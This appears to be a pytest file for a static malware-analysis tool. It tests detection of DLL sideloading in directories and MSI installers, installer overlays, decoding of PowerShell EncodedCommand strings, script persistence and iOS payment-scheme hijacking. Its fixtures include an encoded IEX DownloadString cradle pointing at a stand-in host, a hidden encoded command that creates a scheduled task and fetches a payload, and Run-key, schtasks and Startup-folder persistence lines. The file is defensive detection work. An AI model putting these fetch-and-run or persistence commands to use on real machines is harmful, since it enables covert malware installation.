"""C4c：MSI/目录伴生 DLL 字符串、安装器载荷识别、脚本持久化与 EncodedCommand 解码、iOS 支付 Scheme 抢注。"""

from __future__ import annotations

import base64
import hashlib
from pathlib import Path

import pytest

from fxapk.analyzers.ios_bundle import IosBundleAnalyzer
from fxapk.analyzers.windows_pe import WindowsPeAnalyzer, _decode_encoded_command, _script_persistence_and_decoded
from fxapk.core import pipeline, visibility, windows_loader
from fxapk.core.models import AnalysisConfig, Confidence
from fxapk.core.sample_intake import KIND_WINDOWS_DIR, KIND_WINDOWS_MSI
from tests.test_ios_bundle_and_crossplatform import _ctx_with_ios_bundle
from tests.test_msi_ole_loader import (
    COLUMNS, I2, I4, S72, Pool, build_cab, build_cfb, encode_msi_name, mszip_folder, table, tname,
)
from tests.test_pe_static import INTER, LEAF
from tests.test_windows_zip_sideload import _endpoint_values, _finding_ids, _make_pe

SIDE_URL = b"https://sideload-c2.synthetic.test/beacon"
SIGNED_SIDE_URL = b"https://signed-same.synthetic.test/x"


def _host_and_dlls() -> tuple[bytes, bytes, bytes]:
    host = _make_pe([("proxy.dll", ["Init"]), ("helper.dll", ["Go"])], signed_certs=[INTER, LEAF], signer_index=1)
    bad = _make_pe([("KERNEL32.dll", ["Sleep"])], is_dll=True, strings=[SIDE_URL])
    same = _make_pe([("KERNEL32.dll", ["Sleep"])], is_dll=True, strings=[SIGNED_SIDE_URL],
                    signed_certs=[INTER, LEAF], signer_index=1)
    return host, bad, same


def test_dir_sideload_extracts_strings_only_from_suspicious_dlls(tmp_path: Path) -> None:
    host, bad, same = _host_and_dlls()
    app = tmp_path / "bundle"
    app.mkdir()
    (app / "client.exe").write_bytes(host)
    (app / "proxy.dll").write_bytes(bad)
    (app / "helper.dll").write_bytes(same)
    ctx = windows_loader.load_windows_sample(app, AnalysisConfig(online=False), KIND_WINDOWS_DIR)
    rep = pipeline.run(ctx, AnalysisConfig(online=False))
    values = _endpoint_values(rep)
    assert SIDE_URL.decode() in values
    assert SIGNED_SIDE_URL.decode() not in values, "与主程序同签名的伴生 DLL 不算可疑"


def test_msi_sideload_detected_and_strings_extracted(tmp_path: Path) -> None:
    host, bad, same = _host_and_dlls()
    # 同名（大小写不同）两份：先一份与主程序同签名，后一份未签名——逐份核验，提取未签名那份的字符串。
    cab = build_cab([mszip_folder(host + same + bad)], [
        (b"AppExe", len(host), 0, 0), (b"ProxyA", len(same), len(host), 0),
        (b"ProxyDll", len(bad), len(host) + len(same), 0),
    ])
    pool = Pool(codepage=65001, long_refs=False)
    cols = list(COLUMNS) + [
        ("File", 1, "File", S72), ("File", 2, "Component_", S72), ("File", 3, "FileName", 0x0DFF),
        ("File", 4, "FileSize", I4), ("File", 5, "Version", 0x1D48), ("File", 6, "Language", 0x1D14),
        ("File", 7, "Attributes", I2), ("File", 8, "Sequence", I2),
    ]
    file_rows = [
        ("AppExe", "Comp1", "APP~1.EXE|app.exe", len(host), "", "", 0, 1),
        ("ProxyA", "Comp2", "PROXY~2.DLL|Proxy.DLL", len(same), "", "", 0, 2),
        ("ProxyDll", "Comp1", "PROXY~1.DLL|proxy.dll", len(bad), "", "", 0, 3),
    ]
    streams = [
        (tname("_Columns"), table(pool, ["str", "i2", "str", "i2"], [tuple(c) for c in cols])),
        (tname("Property"), table(pool, ["str", "str"], [("ProductName", "Synthetic Suite")])),
        (tname("File"), table(pool, ["str", "str", "str", "i4", "str", "str", "i2", "i2"], file_rows)),
        (tname("Media"), table(pool, ["i2", "i4", "str", "str", "str", "str"], [(1, 3, "", "#disk1.cab", "", "")])),
    ]
    streams = pool.streams() + streams + [(encode_msi_name("disk1.cab"), cab)]
    path = tmp_path / "installer.msi"
    path.write_bytes(build_cfb(streams))
    ctx = windows_loader.load_windows_sample(path, AnalysisConfig(online=False), KIND_WINDOWS_MSI)
    rep = pipeline.run(ctx, AnalysisConfig(online=False))
    assert "WIN-DLL-SIDELOADING-PAIR" in _finding_ids(rep)
    assert SIDE_URL.decode() in _endpoint_values(rep)
    candidates = rep.meta["windows_pe"]["sideload_candidates"]
    assert [c["dll"] for c in candidates] == ["proxy.dll", "proxy.dll"]
    assert sorted(c["member"] for c in candidates) == ["ProxyA", "ProxyDll"]
    assert all(c.get("ambiguous_case_collision") and c["same_directory"] == "unverified" for c in candidates)
    assert rep.meta["windows_pe"]["sideload_strings_extracted"] == ["ProxyDll"]
    (pair,) = [f for f in rep.findings if f.id == "WIN-DLL-SIDELOADING-PAIR"]
    assert pair.confidence == Confidence.MEDIUM and "同目录为推定" in pair.description
    assert SIGNED_SIDE_URL.decode() not in _endpoint_values(rep)


def test_foreign_signer_requires_both_certificate_sets() -> None:
    primary = windows_loader.pe_static.parse_pe(_host_and_dlls()[0], extract_strings=True)
    out = windows_loader._WinOut("windows_dir")  # pyright: ignore[reportPrivateUsage]
    bad = _host_and_dlls()[1]
    entry = {"member": "proxy.dll", "is_signed": True, "signer_sha256s": [], "sha256": hashlib.sha256(bad).hexdigest()}
    windows_loader._attach_sideload_strings(out, primary, [entry], lambda *_a: bad)  # pyright: ignore[reportPrivateUsage]
    assert "sideload_strings_extracted" not in out.summary
    entry.update(is_signed=False, authenticode_status="cms_signer_cert_missing")
    windows_loader._attach_sideload_strings(out, primary, [entry], lambda *_a: bad)  # pyright: ignore[reportPrivateUsage]
    assert "sideload_strings_extracted" not in out.summary, "签名证书缺失不是未签名"
    entry["authenticode_status"] = "unsigned"
    windows_loader._attach_sideload_strings(out, primary, [entry], lambda *_a: bad)  # pyright: ignore[reportPrivateUsage]
    assert out.summary["sideload_strings_extracted"] == ["proxy.dll"]


@pytest.mark.parametrize(("magic", "kind"), [
    (b"\x00\x00\x00\x00\xef\xbe\xad\xdeNullsoftInst", "nsis"),
    (b"zlb\x1aInno Setup Setup Data (6.2.0)", "inno_setup"),
    (b"7z\xbc\xaf\x27\x1c\x00\x04", "7z_sfx"),
])
def test_installer_overlay_is_named_and_partial(tmp_path: Path, magic: bytes, kind: str) -> None:
    del kind  # 参数名只用于用例标识
    app = tmp_path / "bundle"
    app.mkdir()
    (app / "setup.exe").write_bytes(_make_pe([("KERNEL32.dll", ["ExitProcess"])]) + magic + b"\x00" * 64)
    ctx = windows_loader.load_windows_sample(app, AnalysisConfig(online=False), KIND_WINDOWS_DIR)
    rep = pipeline.run(ctx, AnalysisConfig(online=False))
    wp = rep.meta["windows_pe"]
    assert "pe_installer_overlay_unextracted" in wp["coverage_gaps"]
    assert "pe_unrecognized_overlay" not in wp["coverage_gaps"]
    assert visibility._native_visibility(rep.meta)[0] == visibility.VIS_PARTIAL  # pyright: ignore[reportPrivateUsage]


def _enc(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


def test_encoded_command_decodes_any_prefix_and_rejects_noise() -> None:
    token = _enc("IEX (New-Object Net.WebClient).DownloadString('https://stage.synthetic.test/p.ps1')")
    for flag in ("-e", "-ec", "-enc", "-EncodedCommand"):
        _, decoded = _script_persistence_and_decoded([("x.lnk", f"powershell.exe -nop {flag} {token}")])
        assert decoded and "stage.synthetic.test" in decoded[0][1]
    assert _script_persistence_and_decoded([("x", f"notepad.exe -enc {token}")])[1] == []  # 非 PowerShell 宿主
    assert _script_persistence_and_decoded([("x", f"powershell -encodedcat {token}")])[1] == []  # 不是合法缩写
    _, quoted = _script_persistence_and_decoded([("x", f'powershell -EncodedCommand "{token}"')])
    assert quoted and "stage.synthetic.test" in quoted[0][1]


@pytest.mark.parametrize(("text", "flagged"), [
    (r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v a /d b", True),
    (r"Set-ItemProperty -Path HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce -Name a", True),
    (r"reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run", False),
    (r"reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v a /f", False),
    ("schtasks /create /tn upd /tr c:\\x.exe", True),
    ("schtasks /query", False),
    ("explorer shell:startup", False),
    ("copy evil.lnk \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\evil.lnk\"", True),
    ("Copy-Item a.exe shell:startup", True),
])
def test_persistence_requires_write_operations(text: str, flagged: bool) -> None:
    persistence, _ = _script_persistence_and_decoded([("a.bat", text)])
    assert bool(persistence) is flagged
    assert _decode_encoded_command("A" * 20) is None
    assert _decode_encoded_command(base64.b64encode("\x01\x02\x03\x04abcd".encode("utf-16-le")).decode()) is None
    assert _decode_encoded_command(base64.b64encode(b"\xff\xfe\x00\xd8" * 8).decode()) is None


def test_script_persistence_and_decoded_urls_reach_report(tmp_path: Path) -> None:
    app = tmp_path / "bundle"
    app.mkdir()
    (app / "client.exe").write_bytes(_make_pe([("KERNEL32.dll", ["ExitProcess"])]))
    inner = "schtasks /create /tn upd /tr c:\\x.exe; Start-Process https://payload.synthetic.test/a.exe"
    (app / "install.ps1").write_text(
        f"powershell -w hidden -enc {_enc(inner)}\r\n",
        encoding="utf-8",
    )
    (app / "clean.bat").write_text("echo hello\r\n", encoding="utf-8")
    ctx = windows_loader.load_windows_sample(app, AnalysisConfig(online=False), KIND_WINDOWS_DIR)
    rep = pipeline.run(ctx, AnalysisConfig(online=False))
    finding = next(f for f in rep.findings if f.id == "WIN-SCRIPT-PERSISTENCE")
    # 持久化只在解码后的脚本里：须对解码内容做持久化检查。
    assert "scheduled_task" in finding.description and "解码 1 条" in finding.description
    assert all(ev.location == "install.ps1" for ev in finding.evidences)
    assert "https://payload.synthetic.test/a.exe" in _endpoint_values(rep)


@pytest.mark.parametrize(("schemes", "hijacked"), [
    (["alipays", "weixin", "demo"], "alipays, weixin"),
    (["wx1234567890abcdef", "ap2021000000000000"], None),  # SDK 回调 Scheme 是正常接入
])
def test_ios_payment_scheme_hijack(schemes: list[str], hijacked: str | None) -> None:
    bundle = {
        "input_kind": "ios_ipa", "app_root": "Payload/Demo.app/", "bundle_id": "com.synthetic.demo",
        "executable": "Demo", "main_executable": "Payload/Demo.app/Demo",
        "info_plist": {"CFBundleURLTypes": [{"CFBundleURLSchemes": schemes}]},
        "macho": {"architectures": ["arm64"]},
    }
    res = IosBundleAnalyzer().analyze(_ctx_with_ios_bundle(bundle))
    found = [f for f in res.findings if f.id == "IOS-PAYMENT-SCHEME-HIJACK"]
    if hijacked is None:
        assert found == []
    else:
        (finding,) = found
        assert finding.evidences[0].snippet == hijacked


def test_persistence_hidden_in_encoded_command_is_flagged() -> None:
    token = _enc("Register-ScheduledTask -TaskName upd -Action $a")
    persistence, decoded = _script_persistence_and_decoded([("run.lnk", f"powershell -enc {token}")])
    assert decoded and persistence == [("run.lnk", f"powershell -enc {token}")]



def test_asar_members_are_text_resources() -> None:
    from fxapk.analyzers._common import TEXT_RESOURCE_PREFIXES, TEXT_RESOURCE_SUFFIXES, is_text_resource

    for path in ("asar/.env.production", "asar/config/app"):
        assert is_text_resource(path, suffixes=TEXT_RESOURCE_SUFFIXES, prefixes=TEXT_RESOURCE_PREFIXES)
    assert not is_text_resource("asar/native/addon.node", suffixes=TEXT_RESOURCE_SUFFIXES, prefixes=TEXT_RESOURCE_PREFIXES)



@pytest.mark.parametrize("overlay", [None, "nsis"])
def test_installer_overlay_blocks_microsoft_catalog_exemption(overlay: str | None) -> None:
    from tests.test_windows_pe_pipeline import _ctx_with_win_bundle  # pyright: ignore[reportPrivateUsage]

    bundle = {
        "input_kind": "windows_pe", "primary_member": "svchost.exe", "sample_filename": "svchost.exe",
        "pe_ok": True, "pe_is_signed": False, "pe_authenticode_status": "unsigned",
        "pe": {"ok": True, "arch": "x86_64", "version_info": {
            "CompanyName": "Microsoft Corporation", "ProductName": "Microsoft® Windows® Operating System",
            "OriginalFilename": "svchost.exe"}},
    }
    if overlay:
        bundle["installer_overlay"] = overlay
    ids = {f.id for f in WindowsPeAnalyzer().analyze(_ctx_with_win_bundle(bundle)).findings}
    # 带安装器自解压载荷的「系统组件」不享受目录签名豁免。
    expected = "WIN-UNSIGNED-VENDOR-SPOOF" if overlay else "WIN-UNSIGNED-CATALOG-UNVERIFIED"
    assert expected in ids


@pytest.mark.parametrize(("same_directory", "confidence"), [
    (None, Confidence.HIGH),
    ("unverified", Confidence.MEDIUM),
])
def test_sideload_pair_confidence_follows_directory_verification(
    same_directory: str | None, confidence: Confidence
) -> None:
    from tests.test_windows_pe_pipeline import _ctx_with_win_bundle  # pyright: ignore[reportPrivateUsage]

    dll = {"dll": "proxy.dll", "member": "ProxyDll", "pe_ok": True, "is_signed": False,
           "authenticode_status": "unsigned", "sha256": "0" * 64}
    if same_directory:
        dll["same_directory"] = same_directory
    bundle = {"input_kind": "windows_msi", "primary_member": "AppExe", "sample_filename": "AppExe",
              "pe_ok": True, "pe_is_signed": True, "pe_authenticode_status": "cms_parsed",
              "pe": {"ok": True, "arch": "x86_64"}, "sideload_candidates": [dll]}
    (pair,) = [f for f in WindowsPeAnalyzer().analyze(_ctx_with_win_bundle(bundle)).findings
               if f.id == "WIN-DLL-SIDELOADING-PAIR"]
    assert pair.confidence == confidence
